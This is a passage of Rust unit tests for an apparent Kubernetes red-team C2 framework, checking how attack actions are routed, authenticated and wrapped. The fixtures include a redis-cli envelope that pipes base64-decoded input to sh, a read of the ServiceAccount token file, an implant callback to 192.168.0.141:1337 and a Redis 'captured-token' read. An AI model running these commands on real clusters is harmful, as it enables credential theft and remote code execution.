        let error_text = format!("{error:?}");
        assert!(!error_text.contains("header.payload.signature"));
        assert!(!error_text.contains("password"));

        let (record, _) =
            campaign.record_preparation_failure(&request, &repository_armory(), &error);
        let record_json = serde_json::to_string(&record).unwrap();
        assert!(!record_json.contains("header.payload.signature"));
        assert!(!record_json.contains("password"));
        assert!(record.command.is_empty());
    }
}

#[test]
fn legacy_token_entity_id_is_normalized_but_conflicts_and_raw_tokens_are_rejected() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "default");
    let target_id = target.entity_id().0;
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);
    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", None);

    let mut parameter = action_request(&target_id, None);
    parameter
        .args
        .insert("K8S_AUTH".to_string(), auth_identity_id.clone());
    let exec = campaign
        .prepare_action(parameter, &armory)
        .expect("declared K8S_AUTH parameter should select the identity");
    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(auth_identity_id.as_str())
    );
    assert!(!exec.args.contains_key("K8S_AUTH"));

    let mut canonical_parameter_duplicate = action_request(&target_id, None);
    canonical_parameter_duplicate.auth_identity_id = Some(auth_identity_id.clone());
    canonical_parameter_duplicate
        .args
        .insert("K8S_AUTH".to_string(), auth_identity_id.clone());
    let exec = campaign
        .prepare_action(canonical_parameter_duplicate, &armory)
        .expect("matching canonical and parameter selectors should normalize");
    assert!(!exec.args.contains_key("K8S_AUTH"));

    let mut canonical_parameter_conflict = action_request(&target_id, None);
    canonical_parameter_conflict.auth_identity_id = Some(auth_identity_id.clone());
    canonical_parameter_conflict.args.insert(
        "K8S_AUTH".to_string(),
        "ns/default/sa/different".to_string(),
    );
    assert!(matches!(
        campaign.prepare_action(canonical_parameter_conflict, &armory),
        Err(ExecuteActionError::InvalidInput(message)) if message.contains("different identities")
    ));

    let mut legacy = action_request(&target_id, None);
    legacy
        .args
        .insert("TOKEN".to_string(), auth_identity_id.clone());
    let exec = campaign
        .prepare_action(legacy, &armory)
        .expect("legacy ServiceAccount entity ID should normalize");
    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(auth_identity_id.as_str())
    );
    assert!(!exec.args.contains_key("TOKEN"));

    let mut conflict = action_request(&target_id, None);
    conflict.auth_identity_id = Some(auth_identity_id.clone());
    conflict
        .args
        .insert("TOKEN".to_string(), auth_identity_id.clone());
    assert!(matches!(
        campaign.prepare_action(conflict, &armory),
        Err(ExecuteActionError::InvalidInput(message)) if message.contains("cannot be supplied together")
    ));

    let mut raw = action_request(&target_id, None);
    raw.args
        .insert("TOKEN".to_string(), "header.payload.signature".to_string());
    assert!(matches!(
        campaign.prepare_action(raw, &armory),
        Err(ExecuteActionError::InvalidInput(message)) if message.contains("raw Kubernetes tokens")
    ));
}

#[test]
fn kubernetes_procedure_rejects_missing_auth_identity() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "default");
    let target_id = target.entity_id().0;
    campaign.entities.insert_typed(target);
    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", None);

    assert!(matches!(
        campaign.prepare_action(action_request(&target_id, None), &armory),
        Err(ExecuteActionError::InvalidInput(message)) if message.contains("Authenticate As")
    ));
}

#[test]
fn kubectl_kubeconfig_auth_uses_explicit_environment_flag() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", None);

    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(credential_id.clone());
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("active kubeconfig should prepare");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(credential_id.as_str())
    );
    assert_eq!(
        exec.procedure.command,
        "kubectl --kubeconfig \"$KUBECONFIG\" get pods"
    );
    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert!(!exec.args.contains_key("TOKEN"));
    assert!(!exec.args.contains_key("K8S_AUTH"));
}

#[test]
fn knowledge_only_kubeconfig_cannot_be_selected_for_execution() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let credential = K8sCredential::new("https://cluster.example").with_name("discovered");
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", None);

    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(credential_id.clone());
    assert!(matches!(
        campaign.prepare_action(request, &armory),
        Err(ExecuteActionError::InvalidInput(message))
            if message.contains(&format!("authentication identity '{credential_id}' is not eligible"))
    ));
}

#[test]
fn active_client_control_command_rejects_service_account_identity() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "default");
    let target_id = target.entity_id().0;
    campaign.entities.insert_typed(target);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);
    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            operation: ProcedureOperation::KubernetesExecSession {
                interactive: "true".to_string(),
                container: String::new(),
            },
            ..Procedure::new("shell", "c2.kubectl_exec()")
        }],
        ..Ttp::new("test-ttp", "Test TTP", "Discovery")
    }]);

    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(auth_identity_id);
    assert!(matches!(
        campaign.prepare_action(request, &armory),
        Err(ExecuteActionError::InvalidInput(message))
            if message.contains("cannot realize a ServiceAccount")
    ));
}

#[test]
fn prepare_action_grounds_binary_against_target_for_direct_path() {
    // When targeting a pod directly, a non-standard binary path on that pod
    // should be substituted into the procedure command.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut target = Pod::new("victim", "default");
    target.system.set_binary("kubectl", "/tmp/kubectl");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", None);
    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(auth_identity_id);
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("should prepare action");

    assert!(
        exec.procedure.command.starts_with("/tmp/kubectl"),
        "kubectl should be resolved to /tmp/kubectl, got: {}",
        exec.procedure.command
    );
}

#[test]
fn prepare_action_grounds_binary_on_direct_callback_system() {
    use ran_domain::UnknownSystem;

    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut target = UnknownSystem::new("agent-worker");
    target.system.sessions.push(SessionInfo {
        id: "c2-ran-1337".to_string(),
        kind: "tcp".to_string(),
        port: Some(1337),
        status: SessionStatus::Active,
    });
    target.system.set_binary("ranplant", "/tmp/ranplant");
    let target_id = target.entity_id();
    campaign.insert_entity(&target);

    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            tool: Some("ranplant".to_string()),
            operation: ProcedureOperation::StartRanplantSession {
                listener_port: "1337".to_string(),
            },
            ..Procedure::new(
                "native",
                "ranplant connect --host 192.168.0.141 --port 1337 --detach",
            )
        }],
        ..Ttp::new("test-ttp", "Start Ranplant Session", "Execution")
    }]);
    let exec = campaign
        .prepare_action(action_request(&target_id.0, None), &armory)
        .expect("callback system should prepare through its active session");

    assert_eq!(
        exec.procedure.command,
        "/tmp/ranplant connect --host 192.168.0.141 --port 1337 --detach"
    );
    assert!(matches!(
        exec.operation,
        ExecutionOperation::StartRanplantSession {
            ref command,
            listener_port: 1337,
        } if command == "/tmp/ranplant connect --host 192.168.0.141 --port 1337 --detach"
    ));
}

#[test]
fn execute_in_shell_grounds_the_submitted_command_directly() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut target = Pod::new("victim", "agent-system");
    target.system.set_binary("kubectl", "/tmp/kubectl");
    target.system.set_binary("sh", "/bin/sh");
    target
        .system
        .binaries
        .insert("bash".to_string(), BinaryPresence::Absent);
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../armory/TTPs");
    let armory = Armory::load_from_dir(armory_path).expect("repository armory should load");
    let mut request = ExecuteActionRequest {
        participant: None,
        action_id: "execute-in-shell".to_string(),
        target_id,
        exec_system_id: None,
        auth_identity_id: None,
        procedure_id: None,
        args: HashMap::from([
            (
                "COMMAND".to_string(),
                "kubectl -n agent-system get serviceaccounts -o yaml".to_string(),
            ),
            ("ARGS".to_string(), String::new()),
        ]),
        execution_timeout_seconds: None,
        reasoning: None,
    };
    request
        .args
        .insert("BACKGROUND".to_string(), "false".to_string());

    let exec = campaign
        .prepare_action(request, &armory)
        .expect("execute-in-shell should prepare");

    assert_eq!(
        exec.procedure.command,
        "/tmp/kubectl -n agent-system get serviceaccounts -o yaml"
    );
    assert_eq!(exec.procedure.id, "shell");
    assert_eq!(exec.procedure.tool.as_deref(), Some("sh"));
    assert_eq!(
        exec.args.get("NAMESPACE").map(String::as_str),
        Some("agent-system")
    );
    assert_eq!(
        exec.args.get("POD_NAME").map(String::as_str),
        Some("victim")
    );
}

#[test]
fn execute_in_shell_preserves_nested_shell_variables() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "agent-system");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../armory/TTPs");
    let armory = Armory::load_from_dir(armory_path).expect("repository armory should load");
    let command = r#"sh -lc 'for f in /tmp/a; do echo "$f"; done'"#;
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "execute-in-shell".to_string(),
        target_id,
        exec_system_id: None,
        auth_identity_id: None,
        procedure_id: None,
        args: HashMap::from([
            ("COMMAND".to_string(), command.to_string()),
            ("ARGS".to_string(), String::new()),
            ("BACKGROUND".to_string(), "false".to_string()),
        ]),
        execution_timeout_seconds: None,
        reasoning: None,
    };

    let exec = campaign
        .prepare_action(request, &armory)
        .expect("execute-in-shell should prepare");

    assert_eq!(exec.procedure.command, command);
    assert!(exec.procedure.command.contains("$f"));
    assert!(!exec.procedure.command.contains(r#"echo """#));
}

#[test]
fn prepare_action_resolves_compound_argument_defaults() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "agent-system");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let mut ttp = Ttp::new("compound-default", "Compound default", "Execution");
    ttp.params = vec![
        TtpParam {
            name: "SUBJECT".to_string(),
            param_type: "string".to_string(),
            description: String::new(),
            required: true,
            default: "runner".to_string(),
            options: Vec::new(),
        },
        TtpParam {
            name: "ROLE_NAME".to_string(),
            param_type: "string".to_string(),
            description: String::new(),
            required: true,
            default: "nsadmin".to_string(),
            options: Vec::new(),
        },
        TtpParam {
            name: "BINDING_NAME".to_string(),
            param_type: "string".to_string(),
            description: String::new(),
            required: true,
            default: "${SUBJECT}-${ROLE_NAME}".to_string(),
            options: Vec::new(),
        },
    ];
    ttp.procedures
        .push(Procedure::new("shell", "echo ${BINDING_NAME}"));
    let armory = Armory::from_ttps(vec![ttp]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "compound-default".to_string(),
                target_id,
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("compound defaults should prepare");

    assert_eq!(exec.args["BINDING_NAME"], "runner-nsadmin");
    assert_eq!(exec.procedure.command, "echo runner-nsadmin");
}

#[test]
fn prepare_action_grounds_declared_tool_when_not_first_word() {
    // Regression: deploy_container uses `tool: kubectl` but the command starts
    // with `export TOKEN=...; echo '...' | kubectl apply`. The declared tool
    // must be grounded even when it is not the first word of the command.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut target = Pod::new("victim", "default");
    target.system.set_binary("kubectl", "/tmp/kubectl");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let cmd = "echo '{}' | kubectl ${K8S_AUTH} apply -f - && kubectl ${K8S_AUTH} wait pod/foo";
    let armory = armory_with_command("test-ttp", cmd, Some("kubectl"));
    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(auth_identity_id);
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("should prepare action");

    assert!(
        exec.procedure.command.contains("/tmp/kubectl"),
        "kubectl should be resolved to /tmp/kubectl, got: {}",
        exec.procedure.command
    );
    assert!(
        !exec.procedure.command.contains(" kubectl ")
            && !exec.procedure.command.contains("| kubectl"),
        "bare kubectl should not remain in command, got: {}",
        exec.procedure.command
    );
}

#[test]
fn prepare_action_grounds_inner_binary_before_rce_envelope_wrapping() {
    // When a command is routed through an RCE hop (rce.can-exec), the inner
    // binary name must be resolved against the final target's binary map
    // BEFORE the RCE envelope is applied, so the embedded command references
    // the correct path (e.g. /tmp/kubectl, not bare kubectl).
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // Entry pod: C2 has direct exec into it.
    let entry = Pod::new("entry-pod", "default");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    // Redis pod: only reachable via RCE from entry-pod.
    // kubectl was dropped here at /tmp/kubectl.
    let mut redis_pod = Pod::new("redis-pod", "default");
    redis_pod.system.set_binary("kubectl", "/tmp/kubectl");
    let redis_id = redis_pod.entity_id().0.clone();
    campaign.entities.insert_typed(redis_pod);

    // RCE relation with envelope from entry → redis.
    let envelope = r#"redis-cli eval "$(echo ${CMD} | base64 -d | sh)" 0"#;
    let rce_rel = RceCanExec::new(&entry_id, &redis_id).with_envelope(envelope.to_string());
    push_relation(&mut campaign, &rce_rel);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods -n default", None);
    let mut request = action_request(&redis_id, None);
    request.auth_identity_id = Some(auth_identity_id);
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("should prepare action via RCE hop");

    // The final command should embed /tmp/kubectl (not bare kubectl) inside the
    // redis-cli envelope.
    assert!(
        exec.procedure.command.contains("/tmp/kubectl"),
        "kubectl should be resolved to /tmp/kubectl inside the RCE envelope, got: {}",
        exec.procedure.command
    );
    assert!(
        !exec.procedure.command.starts_with("kubectl"),
        "bare 'kubectl' should not be the outer command, got: {}",
        exec.procedure.command
    );
    // The C2 kubectl-execs into the entry pod, which then runs the RCE envelope.
    assert_eq!(
        exec.exec_entity(),
        entry_id,
        "C2 should exec into entry-pod"
    );
}

#[test]
fn prepare_action_wraps_kubelet_sink_with_ran_ws_envelope() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let attacker = Pod::new("entry-hall-pod", "default");
    let attacker_id = attacker.entity_id().0.clone();
    campaign.entities.insert_typed(attacker);
    push_exec_edge(&mut campaign, "sa/default/ran", &attacker_id);

    let node = K8sNode::new("cplane-01");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let mut target = Pod::new("argocd-application-controller-0", "argocd");
    target.containers.push(Container {
        name: "main".to_string(),
        image: "argocd/controller".to_string(),
        args: vec![],
        ports: vec![],
        volume_mounts: vec![],
    });
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    push_relation(
        &mut campaign,
        &ran_domain::KubeletExecSource::new(&attacker_id, &node_id)
            .with_envelope("ran-ws --token abc.jwt.token -- ${CMD}")
            .with_output_transform(OutputTransformKind::JsonEnvelope),
    );
    push_kubelet_exec_edge(&mut campaign, &node_id, &target_id);

    let armory = armory_with_command(
        "test-kubelet-wrap",
        "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
        None,
    );
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "test-kubelet-wrap".to_string(),
                target_id: target_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare action through kubelet channel");

    assert!(
        exec.procedure
            .command
            .starts_with("ran-ws --token abc.jwt.token -- "),
        "expected ran-ws kubelet envelope, got: {}",
        exec.procedure.command
    );
    assert!(
        exec.procedure
            .command
            .contains("ran-ws --token abc.jwt.token -- cat /var/run/secrets/kubernetes.io/serviceaccount/token"),
        "expected direct inner command in ran-ws envelope, got: {}",
        exec.procedure.command
    );
    assert!(
        !exec.procedure.command.contains("kubectl exec -n argocd"),
        "kubelet sink hop should not inject kubectl exec, got: {}",
        exec.procedure.command
    );
}

#[test]
fn prepare_action_rejects_discovered_kubelet_path_when_ranplant_is_absent() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut attacker = Pod::new("entry-hall-pod", "default");
    attacker
        .system
        .binaries
        .insert("ranplant".into(), BinaryPresence::Absent);
    let attacker_id = attacker.entity_id().0.clone();
    campaign.entities.insert_typed(attacker);
    push_exec_edge(&mut campaign, "sa/default/ran", &attacker_id);

    let node = K8sNode::new("cplane-01");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let mut target = Pod::new("argocd-application-controller-0", "argocd");
    target.containers.push(Container {
        name: "main".to_string(),
        image: "argocd/controller".to_string(),
        args: vec![],
        ports: vec![],
        volume_mounts: vec![],
    });
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    // Historical edge shape: kubelet source relation exists but carries no
    // envelope metadata (e.g. from an older install marker expansion).
    push_relation(
        &mut campaign,
        &ran_domain::KubeletExecSource::new(&attacker_id, &node_id),
    );
    push_kubelet_exec_edge(&mut campaign, &node_id, &target_id);

    let armory = armory_with_command(
        "test-kubelet-fallback",
        "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
        None,
    );
    let error = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "test-kubelet-fallback".to_string(),
                target_id: target_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect_err("known absent transport tool must fail closed");
    assert!(matches!(error, ExecuteActionError::NoExecChannel(_)));
}

#[test]
fn prepare_action_with_caller_selected_execution_system_routes_to_serviceaccount_target() {
    // A ServiceAccount is the semantic target, while the selected pod is the
    // physical execution destination and must be reached via its channel.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut entry = Pod::new("exec-source", "source-ns");
    entry.system.set_binary("kubectl", "/tmp/kubectl");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);

    let ingress = Pod::new("ingress-source", "source-ns");
    let ingress_id = ingress.entity_id().0.clone();
    campaign.entities.insert_typed(ingress);
    push_exec_edge(&mut campaign, "sa/default/ran", &ingress_id);
    push_relation(
        &mut campaign,
        &RceCanExec::new(&ingress_id, &entry_id)
            .with_envelope("redis-cli EVAL \"${CMD}\" 0".to_string()),
    );

    let target_pod = Pod::new("argocd-application-controller-0", "argocd");
    let target_pod_id = target_pod.entity_id().0.clone();
    campaign.entities.insert_typed(target_pod);

    let sa = ServiceAccount::new("argocd-application-controller", "argocd");
    let sa_id = sa.entity_id().0.clone();
    campaign.entities.insert_typed(sa);
    push_relation(&mut campaign, &Uses::new(&target_pod_id, &sa_id));
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let armory = armory_with_command("read-token", "kubectl ${K8S_AUTH} get pods", None);
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "read-token".to_string(),
                target_id: sa_id.clone(),
                exec_system_id: Some(entry_id.clone()),
                auth_identity_id: Some(auth_identity_id),
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should route through the selected pod's RCE channel");

    assert_eq!(exec.target_id, sa_id, "semantic target must stay the SA");
    assert_eq!(
        exec.exec_entity(),
        ingress_id,
        "C2 must enter the RCE channel through its reachable source"
    );
    assert_eq!(
        exec.exec_chain,
        vec![ingress_id, entry_id.clone()],
        "the chain must reach the selected execution pod"
    );
    assert!(
        exec.procedure
            .command
            .contains("/tmp/kubectl --token header.payload.signature get pods"),
        "the RCE payload must use the selected execution system's resolved binary path: {}",
        exec.procedure.command
    );
}

#[test]
fn token_execution_automatically_uses_controlled_system_for_namespace_target() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut source = Pod::new("agent-worker", "agent-system");
    source
        .system
        .set_binary("kubectl", "/usr/local/bin/kubectl");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &source_id);

    let namespace = Namespace::new("oopservability");
    let namespace_id = namespace.entity_id().0;
    campaign.entities.insert_typed(namespace);

    let auth_identity_id = insert_test_auth_service_account(&mut campaign);
    let armory = armory_with_command(
        "get-pods",
        "kubectl ${K8S_AUTH} get pods -n oopservability",
        Some("kubectl"),
    );
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "get-pods".to_string(),
                target_id: namespace_id.clone(),
                exec_system_id: None,
                auth_identity_id: Some(auth_identity_id),
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("a Kubernetes API action should use a controlled execution source");

    assert_eq!(
        exec.target_id, namespace_id,
        "semantic target must stay intact"
    );
    assert_eq!(exec.exec_entity(), source_id);
    assert_eq!(exec.exec_chain, vec![source_id]);
    assert!(exec
        .procedure
        .command
        .contains("/usr/local/bin/kubectl --token"));
}

#[test]
fn prepare_action_with_unknown_namespace_source_uses_its_active_session() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut source = Pod::new("source", "?");
    let source_id = source.entity_id().0.clone();
    source.system.sessions.push(SessionInfo {
        id: "listener-session".to_string(),
        kind: "tcp".to_string(),
        port: Some(4444),
        status: SessionStatus::Active,
    });
    campaign.entities.insert_typed(source);

    let target = ServiceAccount::new("target", "?");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    let armory = armory_with_command("regular-action", "id", None);
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "regular-action".to_string(),
                target_id: target_id.clone(),
                exec_system_id: Some(source_id.clone()),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("the listener session should make the provisional pod executable");

    assert_eq!(exec.target_id, target_id);
    assert_eq!(exec.exec_entity(), source_id);
    assert_eq!(exec.exec_system_id, "session/listener-session");
}

#[test]
fn prepare_action_with_caller_supplied_source_keeps_direct_execution_for_node_target() {
    // Regression: node-proxy actions target a Node semantically but should run
    // on the caller-selected foothold pod. Do not require an exec-channel path
    // from source pod to node.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let entry = Pod::new("entry-hall", "dungeon");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    let node = K8sNode::new("cplane-01");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let armory = armory_with_command(
        "node-proxy-check",
        "kubectl ${K8S_AUTH} get --raw /api/v1/nodes/${NODE}/proxy/pods",
        None,
    );

    let mut args = HashMap::new();
    args.insert("NODE".to_string(), "cplane-01".to_string());

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "node-proxy-check".to_string(),
                target_id: node_id.clone(),
                exec_system_id: Some(entry_id.clone()),
                auth_identity_id: Some(auth_identity_id),
                procedure_id: None,
                args,
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("node target with caller source should execute from source pod");

    assert_eq!(
        exec.target_id, node_id,
        "semantic target must stay the node"
    );
    assert_eq!(
        exec.exec_entity(),
        entry_id,
        "caller-selected source must remain execution entity"
    );
    assert_eq!(
        exec.exec_chain,
        vec![entry_id.clone()],
        "node target should not force source->node exec-channel traversal"
    );
}

#[test]
fn prepare_action_exec_system_same_as_target_still_uses_channel_hops() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let entry = Pod::new("entry-hall", "dungeon");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    let redis = Pod::new("redis.10-244-1-7", "oopservability");
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);

    let rce_rel = RceCanExec::new(&entry_id, &redis_id)
        .with_envelope("redis-cli eval \"$(echo ${CMD} | base64 -d | sh)\" 0".to_string());
    push_relation(&mut campaign, &rce_rel);

    // Simulates frontend defaulting exec_system_id to target_id.
    let exec = campaign
        .prepare_action(
            action_request(&redis_id, Some(&redis_id)),
            &minimal_armory("test-ttp"),
        )
        .expect("should still resolve via channel path");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(
        exec.target_id, redis_id,
        "semantic target must be the requested redis pod"
    );
    assert_eq!(
        exec.exec_entity(),
        entry_id,
        "physical exec entity must be the first hop, not target pod directly"
    );
}

fn source_side_redis_armory() -> Armory {
    Armory::from_ttps(vec![Ttp {
        params: vec![
            TtpParam {
                name: "TARGET".to_string(),
                param_type: "string".to_string(),
                description: "Redis address".to_string(),
                required: true,
                default: "${TARGET.IP}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "PORT".to_string(),
                param_type: "int".to_string(),
                description: "Redis port".to_string(),
                required: true,
                default: "6379".to_string(),
                options: vec![],
            },
        ],
        procedures: vec![Procedure {
            tool: Some("redis-cli".to_string()),
            run_on_target: Some(false),
            ..Procedure::new(
                "redis-cli",
                "redis-cli -h ${TARGET} -p ${PORT} --raw GET captured-token",
            )
        }],
        ..Ttp::new(
            "source-side-redis-read",
            "Source-side Redis read",
            "Credential Access",
        )
    }])
}

fn campaign_with_redis_rce() -> (Campaign, String, String) {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut entry = Pod::new("entry-hall", "dungeon");
    entry.system.set_binary("redis-cli", "/opt/bin/redis-cli");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    let mut redis = Pod::new("redis", "oopservability");
    redis.system.ips.push("10.0.0.11".parse().unwrap());
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);
    push_relation(
        &mut campaign,
        &RceCanExec::new(&entry_id, &redis_id).with_envelope("redis-rce ${CMD}".to_string()),
    );

    (campaign, entry_id, redis_id)
}

#[test]
fn source_side_procedure_keeps_redis_as_target_but_runs_on_foothold() {
    let (mut campaign, entry_id, redis_id) = campaign_with_redis_rce();

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "source-side-redis-read".to_string(),
                target_id: redis_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &source_side_redis_armory(),
        )
        .expect("source-side command should use the non-target foothold");

    assert_eq!(exec.target_id, redis_id);
    assert_eq!(exec.exec_chain, vec![entry_id]);
    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(
        exec.procedure.command,
        "/opt/bin/redis-cli -h 10.0.0.11 -p 6379 --raw GET captured-token"
    );
    assert!(!exec.procedure.command.contains("redis-rce"));
}

#[test]
fn source_side_procedure_rejects_conflicting_explicit_target_execution_hint() {
    let (mut campaign, _entry_id, redis_id) = campaign_with_redis_rce();

    let error = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "source-side-redis-read".to_string(),
                target_id: redis_id.clone(),
                exec_system_id: Some(redis_id.clone()),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &source_side_redis_armory(),
        )
        .expect_err("conflicting caller constraints must not be discarded");
    assert!(
        matches!(error, ExecuteActionError::InvalidInput(message) if message.contains("runOnTarget: false"))
    );
}

#[test]
fn source_side_procedure_fails_when_only_target_is_reachable() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut redis = Pod::new("redis", "oopservability");
    redis.system.ips.push("10.0.0.11".parse().unwrap());
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);
    push_exec_edge(&mut campaign, "sa/default/ran", &redis_id);

